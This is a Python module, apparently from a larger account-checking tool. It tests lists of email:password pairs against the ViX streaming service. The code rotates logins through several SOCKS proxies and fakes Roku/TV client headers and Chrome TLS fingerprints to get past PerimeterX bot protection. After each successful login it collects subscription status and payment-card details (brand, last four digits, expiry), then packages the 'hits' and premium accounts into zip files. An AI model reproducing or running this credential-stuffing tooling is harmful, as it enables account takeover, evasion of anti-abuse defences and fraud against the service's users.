"""ViX checker (requests-only, dummy-proven 2026-12-15).

Route from the vix.com web bundle (analysed as text):
  POST vix.com/api/proxy/user/create-anon-user {installationId}
    -> 201 {accessToken, userToken, profiles}
  POST identity-api.vix.com/v1/auth/token/reg-user/login
    Bearer anon + {email, password}
    dummy -> 403 {errorCode: INVALID_LOGIN} (real wrong-password;
    without anon token PerimeterX captcha 403 instead)
    NOTE 2026-12-15 evening: web/android/ios platform headers now
    get PerimeterX 403 on login even with anon token; roku/firetv
    platform + tv device-type returns real INVALID_LOGIN dummy and
    live Free capture proven, so headers use roku/tv.
  GraphQL client-api.vix.com/gql/v2 Bearer user + x-vix-user-token:
    currentProfile + userSubscription {activeSubscription,
    pausedSubscription, paymentMethod, hasPastDueInvoice, ...}
Premium only on activeSubscription (state active / future endDate)
or accessLevel SUBSCRIBER; paused/past-due = on-hold; no sub with
profile/subscription data = Free; GraphQL failure = plan-unknown,
never Free. 403 PX / 429 / timeout = bot_blocked/rate_limited
(retrying), never wrong-password. No forum accounts used.
"""
from __future__ import annotations
import json, os, re, threading, time, uuid
import streamcheck as sc

SERVICE = "ViX"; EMOJI = "📺"; CMD = "vix"; TV_CMD = "vix"
BULK_CAP = 500; BULK_CONCURRENCY = 10; GATE_START = 6; BULK_DELAY_S = 0
STOP_VERDICTS = sc.STOP_VERDICTS; MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
ANON_URL = "https://vix.com/api/proxy/user/create-anon-user"
LOGIN_URL = "https://identity-api.vix.com/v1/auth/token/reg-user/login"
GQL_URL = "https://client-api.vix.com/gql/v2"
_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
       "AppleWebKit/537.36 (KHTML, like Gecko) "
       "Chrome/137.0.0.0 Safari/537.36")
parse_vix_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength
def parse_vix_cookies(data, filename=""):
    return sc.parse_cookies(data, filename,
                            session_names=("accessToken", "access_token"))
def extract_vix_code(text): return None

_PROXIES = [p.strip() for p in os.environ.get(
    "VIX_PROXIES",
    "direct,socks5h://127.0.0.1:18081,socks5h://127.0.0.1:18082,"
    "socks5h://127.0.0.1:18085,socks5h://127.0.0.1:18084,"
    "socks5h://127.0.0.1:18083").split(",")
    if p.strip()]
_bad_until = {}
_anon_cache = {}  # proxy -> (token, user_token, expiry)
_lock = threading.Lock()
_anon_locks = {}
def _anon_lock_for(proxy):
    with _lock:
        return _anon_locks.setdefault(proxy, threading.Lock())
_warmed = [False]
_rr = [0]
def _proxy_order():
    now = time.time()
    with _lock:
        _rr[0] += 1
        start = _rr[0] % max(1, len(_PROXIES))
        bad = dict(_bad_until)
    # True round-robin across direct + owned egress (all dummy-
    # proven wrong_password 2026-12-15 except 18086 PX-blocked,
    # dropped): spreading logins per-IP is the speed lever;
    # forcing direct first hammered one IP (PerimeterX).
    ordered = _PROXIES[start:] + _PROXIES[:start]
    good = [p for p in ordered if bad.get(p, 0) <= now]
    return good or ordered
def _mark_bad(proxy):
    with _lock:
        _bad_until[proxy] = time.time() + 120
def _session(proxy):
    try:
        from curl_cffi import requests as curl_requests
        s = curl_requests.Session(impersonate="chrome")
    except Exception:
        import requests as _rq
        s = _rq.Session()
    if proxy and proxy != "direct":
        s.proxies = {"http": proxy, "https": proxy}
        try:
            s.trust_env = False
        except Exception:
            pass
    return s
def _headers(install_id, token=None, user_token=None):
    h = {"User-Agent": _UA, "Origin": "https://vix.com",
         "Referer": "https://vix.com/es-mx",
         "Content-Type": "application/json",
         "Accept": "application/json",
         "x-vix-platform": "roku",
         "x-vix-app-version": "v2.39.1",
         "x-vix-device-type": "tv",
         "x-vix-country-code": "MX",
         "x-vix-install-id": install_id}
    if token:
        h["Authorization"] = "Bearer " + token
    if user_token:
        h["x-vix-user-token"] = user_token
    return h
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()}, "token": None}

_SECRET_KEY = re.compile(
    r"token|password|secret|cookie|authorization|email|avatar|url|"
    r"phone|address|card_number|pan|cvv|cvc|receipt|deeplink", re.I)
def _extra_fields(*objs):
    out = {}
    def walk(obj, prefix="", depth=0):
        if depth > 4 or len(out) >= 40:
            return
        if isinstance(obj, dict):
            for k, v in obj.items():
                key = "%s.%s" % (prefix, k) if prefix else str(k)
                if _SECRET_KEY.search(str(k)):
                    continue
                if isinstance(v, (dict, list)):
                    walk(v, key, depth + 1)
                elif v not in (None, "", [], {}):
                    out[key] = v
        elif isinstance(obj, list):
            for i, v in enumerate(obj[:5]):
                walk(v, "%s[%d]" % (prefix, i), depth + 1)
    for o in objs:
        walk(o)
    return out or None
def _first(objs, keys):
    for o in objs:
        v = sc.deep(o, keys)
        if v not in (None, "", [], {}):
            return v
    return None

_GQL = """
query VixCapture {
  currentProfile {
    accessLevel accessLevelTier id name requestCountry userId
    isMainProfile isKidProfile pinConfigured profileId
    subscriptionProviders hasVixAccount outboundProvider
    hasLoggedOnce isAdsAllowed installDate
    pausedSubscription { state source }
  }
  userSubscription {
    hasActiveSubscription hasPastDueInvoice canAccessPaymentsHistory
    activeSubscription {
      state autoRenew trialEndDate gracePeriod gracePeriodEndDate
      endDate currency subtotalAmount totalAmount taxAmount
      source type partner
      plan {
        name tier price billingPeriodUnit billingPeriodLength
        hasFreeTrial summary
        paymentOptions { paymentMethodTypeKey planId }
      }
      planPackage {
        eligibleToActivatePackage
        packageEntitlement {
          activatedAt createdAt expiredAt pausedAt state subjectId
          updatedAt source { planId planName }
        }
      }
    }
    pausedSubscription {
      state autoRenew trialEndDate gracePeriod gracePeriodEndDate
      endDate currency subtotalAmount totalAmount taxAmount
      source type partner
      plan {
        name tier price billingPeriodUnit billingPeriodLength
        hasFreeTrial
        paymentOptions { paymentMethodTypeKey planId }
      }
    }
    paymentMethod {
      objectType cardType lastFourDigits expirationMonth expirationYear
    }
    purchasedEntitlementItems { code }
    loyaltyPrograms { source }
    cancelOptions { canCancel }
  }
}
"""

def build_capture(email, login, profile, sub_data, subs_ok,
                  live_check=None):
    login = login if isinstance(login, dict) else {}
    prof = profile if isinstance(profile, dict) else {}
    us = sub_data if isinstance(sub_data, dict) else {}
    active = us.get("activeSubscription") \
        if isinstance(us.get("activeSubscription"), dict) else None
    paused = us.get("pausedSubscription") \
        if isinstance(us.get("pausedSubscription"), dict) else None
    if not paused and isinstance(prof.get("pausedSubscription"), dict):
        paused = prof["pausedSubscription"]
    sub = active or paused or {}
    plan_obj = sub.get("plan") if isinstance(sub.get("plan"), dict) else {}
    expiry = sc.fmt_date(sub.get("endDate") or sub.get("expiry")
                         or sub.get("expiresAt"))
    days = sc.days_left(expiry) if expiry else None
    state = str(sub.get("state") or "").strip()
    access = str(login.get("accessLevel")
                 or prof.get("accessLevel") or "").strip()
    tier = plan_obj.get("tier") or prof.get("accessLevelTier")
    past_due = us.get("hasPastDueInvoice") is True
    grace = bool(sub.get("gracePeriod")) or bool(
        sub.get("gracePeriodEndDate"))
    on_hold = True if (paused and not active) or past_due or \
        state.upper() in ("PAUSED", "ON_HOLD", "PAST_DUE",
                          "DUNNING", "GRACE") else None
    active_ok = bool(active) and state.upper() not in (
        "EXPIRED", "CANCELLED", "CANCELED", "ENDED", "FAILED") and \
        (not expiry or (days or -1) >= 0)
    subscriber = access.upper() in (
        "SUBSCRIBER", "PREMIUM", "PAID", "SVOD") or \
        str(tier or "").lower() in ("premium", "paid", "subscriber")
    if active_ok or (subscriber and not on_hold):
        is_premium = True
    elif on_hold:
        is_premium = False
    elif subs_ok or prof:
        is_premium = False
    else:
        is_premium = None
    expired = True if (sub and not active_ok and not on_hold
                       and expiry and (days or 0) < 0) else None
    plan = plan_obj.get("name") or _first(
        [sub], ("planName", "name"))
    opts = plan_obj.get("paymentOptions") or []
    opt = opts[0] if opts and isinstance(opts[0], dict) else {}
    plan_id = opt.get("planId") or _first(
        [sub], ("planId", "plan_id"))
    if not plan and is_premium:
        plan = "ViX Premium"
    if plan and plan_id and str(plan_id) not in str(plan):
        plan = "%s (%s)" % (plan, plan_id)
    pm = us.get("paymentMethod") \
        if isinstance(us.get("paymentMethod"), dict) else {}
    price = plan_obj.get("price")
    if price is None:
        price = sub.get("totalAmount")
    if price is None:
        price = sub.get("subtotalAmount")
    country_raw = prof.get("requestCountry") or _first(
        [prof, sub], ("countryCode", "country", "region"))
    # planId carries market (izzi-mx, google_us...) as fallback
    if not country_raw and plan_id:
        m = re.search(r"[-_](mx|us|co|ar|cl|pe|gt|sv|cr|ng|es|do|"
                      r"ec|bo|py|uy|hn|ni|pa|pr|ve)[-_]", str(plan_id))
        if m:
            country_raw = m.group(1).upper()
    providers = prof.get("subscriptionProviders")
    if isinstance(providers, list):
        providers = ", ".join(str(p) for p in providers) or None
    ent = ((sub.get("planPackage") or {}).get("packageEntitlement")
           if isinstance(sub.get("planPackage"), dict) else None)
    cap = {
        "membership": (plan or "Premium") if is_premium else
                      ("On Hold" if on_hold else
                       "Free" if is_premium is False
                       else "Plan unknown"),
        "plan": plan,
        "plan_id": plan_id,
        "subscription_status": state or (
            "Active" if active_ok else "Paused" if on_hold else
            "Expired" if expired else
            "Free" if is_premium is False else None),
        "is_premium": is_premium,
        "plan_active": True if active_ok else None,
        "plan_unknown": True if is_premium is None else None,
        "access_level": access or None,
        "tier": tier,
        "provider": sub.get("partner") or sub.get("source")
                    or prof.get("outboundProvider") or providers,
        "source": sub.get("source"),
        "type": sub.get("type"),
        "expiry": expiry if (active_ok or on_hold) else expiry,
        "days_left": days if (active_ok or on_hold) else None,
        "auto_renew": sub.get("autoRenew"),
        "billing_cycle": (
            "%s %s" % (plan_obj.get("billingPeriodLength"),
                       plan_obj.get("billingPeriodUnit"))
            if plan_obj.get("billingPeriodUnit") else None),
        "on_hold": on_hold, "expired": expired,
        "trial": True if sub.get("trialEndDate")
                 or plan_obj.get("hasFreeTrial") else None,
        "trial_end": sc.fmt_date(sub.get("trialEndDate")),
        "grace_period": True if grace else None,
        "grace_end": sc.fmt_date(sub.get("gracePeriodEndDate")),
        "past_due": True if past_due else None,
        "price": price, "currency": sub.get("currency"),
        "subtotal": sub.get("subtotalAmount"),
        "tax": sub.get("taxAmount"),
        "payment_method": pm.get("objectType")
                          or opt.get("paymentMethodTypeKey"),
        "card_brand": pm.get("cardType"),
        "card_last4": str(pm.get("lastFourDigits"))[-4:]
                      if pm.get("lastFourDigits") else None,
        "card_expiry": ("%s/%s" % (pm.get("expirationMonth"),
                                   pm.get("expirationYear"))
                        if pm.get("expirationMonth") else None),
        "entitlements": ", ".join(
            str(i.get("code")) for i in
            (us.get("purchasedEntitlementItems") or [])
            if isinstance(i, dict) and i.get("code")) or None,
        "username": prof.get("name"),
        "email_masked": sc.mask_email(email),
        "country": sc.country_label(country_raw) if country_raw else None,
        "profiles_count": len(login.get("profiles") or []) or None,
        "account_id": prof.get("userId") or prof.get("id"),
        "extra_fields": _extra_fields(prof, sub, ent),
        "login_route": "identity-api.vix.com reg-user/login mail:pass",
        "live_check": live_check, "checked_at": sc.checked_at(),
    }
    out = {k: v for k, v in cap.items() if v not in (None, "", [], {})}
    out["is_premium"] = is_premium
    return out

def _login_once(proxy, email, password):
    """Returns (kind, payload): ok|wrong|twofa|problem|infra."""
    s = _session(proxy)
    install = str(uuid.uuid4())
    headers = _headers(install)
    with _lock:
        cached = _anon_cache.get(proxy)
    if cached and cached[2] > time.time():
        anon_tok, anon_user = cached[0], cached[1]
    elif not _anon_lock_for(proxy).acquire(timeout=20):
        return "infra", "network_timeout"
    else:
      try:
        with _lock:
            cached = _anon_cache.get(proxy)
        if cached and cached[2] > time.time():
            anon_tok, anon_user = cached[0], cached[1]
        else:
            try:
                anon = s.post(ANON_URL, json={"installationId": install},
                              headers=headers, timeout=15)
            except Exception as exc:
                return "infra", ("network_timeout" if "timeout" in
                                 str(exc).lower() else "network_error")
            abody = sc.resp_json(anon) or {}
            anon_tok = abody.get("accessToken")
            anon_user = abody.get("userToken")
            if anon.status_code == 429:
                return "infra", "rate_limited"
            if anon.status_code not in (200, 201) or not anon_tok:
                return "infra", "bot_blocked"
            with _lock:
                _anon_cache[proxy] = (anon_tok, anon_user,
                                      time.time() + 3600)
      finally:
        _anon_lock_for(proxy).release()
    try:
        resp = s.post(LOGIN_URL,
                      json={"email": email, "password": password},
                      headers=_headers(install, anon_tok, anon_user),
                      timeout=15)
    except Exception as exc:
        return "infra", ("network_timeout" if "timeout" in
                         str(exc).lower() else "network_error")
    data = sc.resp_json(resp) or {}
    text = (resp.text or "").lower()
    if "invalid_login" in text or "invalid login" in text or \
            (resp.status_code in (400, 401, 403) and
             ("invalid" in text and "token" not in text)):
        return "wrong", None
    if resp.status_code == 429:
        return "infra", "rate_limited"
    if "pxk9" in text or "captcha" in text or \
            "invalid_token" in text or resp.status_code == 403:
        with _lock:
            _anon_cache.pop(proxy, None)
        return "infra", "bot_blocked"
    token = data.get("accessToken") or data.get("access_token")
    if resp.status_code not in (200, 201) or not token:
        if any(w in text for w in ("two-factor", "two factor", "2fa",
                                   "verification code", "otp",
                                   "passwordless")):
            return "twofa", data
        if any(w in text for w in ("suspended", "banned", "disabled",
                                   "locked", "terminated", "blocked")):
            return "problem", data
        cls = sc.classify_error(SERVICE, resp.status_code, resp.text or "")
        if cls:
            return "infra", cls[0]
        return "infra", "login_rejected"
    return "ok", (s, install, token, data)

def _warm_anon():
    # Pre-create anon tokens for every egress in parallel: warm
    # cache = login-only requests (~92/min at conc 10 dummy-
    # proven 2026-12-15 vs ~35/min cold/direct-only).
    def _one(proxy):
        # Anon-token creation only (no login attempt).
        try:
            with _lock:
                cached = _anon_cache.get(proxy)
            if cached and cached[2] > time.time():
                return
            sess = _session(proxy)
            install = str(uuid.uuid4())
            anon = sess.post(ANON_URL,
                             json={"installationId": install},
                             headers=_headers(install), timeout=15)
            abody = sc.resp_json(anon) or {}
            if anon.status_code in (200, 201) and \
                    abody.get("accessToken"):
                with _lock:
                    _anon_cache[proxy] = (
                        abody["accessToken"], abody.get("userToken"),
                        time.time() + 3600)
        except Exception:
            pass
    threads = [threading.Thread(target=_one, args=(p,), daemon=True)
               for p in _PROXIES]
    for t in threads:
        t.start()

def check_vix_account(email, password, session=None):
    with _lock:
        warm = not _warmed[0]
        _warmed[0] = True
    if warm:
        threading.Thread(target=_warm_anon, daemon=True).start()
    last_infra = "bot_blocked"
    for proxy in _proxy_order()[:3]:
        kind, payload = _login_once(proxy, email, password)
        if kind == "wrong":
            return _fail("wrong_password",
                         "ViX email/password doesn't match.", email)
        if kind == "infra":
            last_infra = payload
            _mark_bad(proxy)
            continue
        if kind in ("twofa", "problem"):
            cap = build_capture(email, payload, {}, {}, False,
                                live_check=kind)
            if kind == "twofa":
                cap["twofa"] = True
            else:
                cap["problem_reason"] = "Account banned/suspended"
            return {"alive": True, "verdict": kind,
                    "detail": "ViX %s." % kind, "email": email,
                    "capture": cap, "token": None}
        s, install, token, login = payload
        profile, sub_data, subs_ok = {}, {}, False
        try:
            r = s.post(GQL_URL, json={"query": _GQL},
                       headers=_headers(install, token,
                                        login.get("userToken")),
                       timeout=15)
            body = sc.resp_json(r) or {}
            data = body.get("data") or {}
            if r.status_code == 200 and data:
                profile = data.get("currentProfile") or {}
                sub_data = data.get("userSubscription") or {}
                subs_ok = bool(profile or sub_data)
        except Exception:
            pass
        cap = build_capture(email, login, profile, sub_data,
                            subs_ok, "login ok")
        blob = json.dumps([login, profile], default=str).lower()
        if any(w in blob for w in ('"banned": true', '"suspended": true',
                                   '"disabled": true',
                                   '"is_banned": true',
                                   '"blocked": true')):
            cap["problem_reason"] = "Account banned/suspended"
            return {"alive": True, "verdict": "problem",
                    "detail": "ViX account banned/problem.",
                    "email": email, "capture": cap, "token": None}
        if _first([login, profile], ("twoFactorEnabled",
                                     "two_factor_enabled",
                                     "mfaEnabled", "is2faEnabled")):
            cap["twofa"] = True
            return {"alive": True, "verdict": "twofa",
                    "detail": "ViX 2FA enabled.", "email": email,
                    "capture": cap, "token": None}
        return {"alive": True, "verdict": "alive",
                "detail": "ViX login ok.", "email": email,
                "capture": cap, "token": None}
    return _fail(last_infra,
                 "ViX login blocked/rate-limited on all egress "
                 "(retrying, not wrong password).", email)

def check_vix_cookies(cookies, source_name=""):
    return _fail("unsupported",
                 "ViX cookie check not supported; use mail:pass.")
def try_vix_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported",
            "detail": "ViX TV code login not wired."}

CAPTURE_ROWS = [("Membership", "membership"), ("Plan", "plan"),
 ("Plan ID", "plan_id"), ("Status", "subscription_status"),
 ("Premium", "is_premium"), ("Plan active", "plan_active"),
 ("Access level", "access_level"), ("Tier", "tier"),
 ("Provider", "provider"), ("Source", "source"), ("Type", "type"),
 ("Expiry", "expiry"), ("Days left", "days_left"),
 ("Auto-renew", "auto_renew"), ("Billing cycle", "billing_cycle"),
 ("On Hold", "on_hold"), ("Expired", "expired"), ("Trial", "trial"),
 ("Trial end", "trial_end"), ("Grace period", "grace_period"),
 ("Grace end", "grace_end"), ("Past due", "past_due"),
 ("Price", "price"), ("Currency", "currency"),
 ("Subtotal", "subtotal"), ("Tax", "tax"),
 ("Payment", "payment_method"), ("Card brand", "card_brand"),
 ("Card last4", "card_last4"), ("Card expiry", "card_expiry"),
 ("Entitlements", "entitlements"),
 ("Username", "username"), ("Email", "email_masked"),
 ("Country", "country"), ("Profiles", "profiles_count"),
 ("Account ID", "account_id"),
 ("Login route", "login_route"), ("Live check", "live_check"),
 ("Checked at", "checked_at")]
_FREE_NA = {"expiry", "days_left", "auto_renew", "billing_cycle",
            "on_hold", "trial", "price"}
_GROUPS = [("Plan", "crown", "👑",
            ("membership", "plan", "plan_id", "subscription_status",
             "is_premium", "plan_active", "access_level", "tier",
             "provider", "source", "type", "expiry", "days_left",
             "auto_renew", "billing_cycle", "on_hold", "expired",
             "trial", "trial_end", "grace_period", "grace_end",
             "past_due", "price", "currency", "subtotal", "tax",
             "payment_method", "card_brand", "card_last4",
             "card_expiry", "entitlements")),
 ("Account", "user", "👤",
  ("username", "email_masked", "country", "profiles_count",
   "account_id")),
 ("Check", "key", "🔑", ("login_route", "live_check", "checked_at"))]
def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_vix_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS, _GROUPS,
                          _FREE_NA, footer)
def format_vix_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_vix_progress(done, total, hits=0, premium=0, free=0,
                        failed=0, stage="checking", skipped=0,
                        elapsed_s=None, last_hits=None, bad=None,
                        errors=None, on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits, premium,
                              free, failed, stage, skipped,
                              elapsed_s=elapsed_s, last_hits=last_hits,
                              bad=bad, errors=errors, on_hold=on_hold,
                              expired=expired)
def format_vix_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results, total, meta,
                             stopped)
def render_results_file(results, source_name="", meta=None, stopped=None,
                        total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                             source_name, meta, stopped, total)
def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                        source_name)
def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                                source_name)
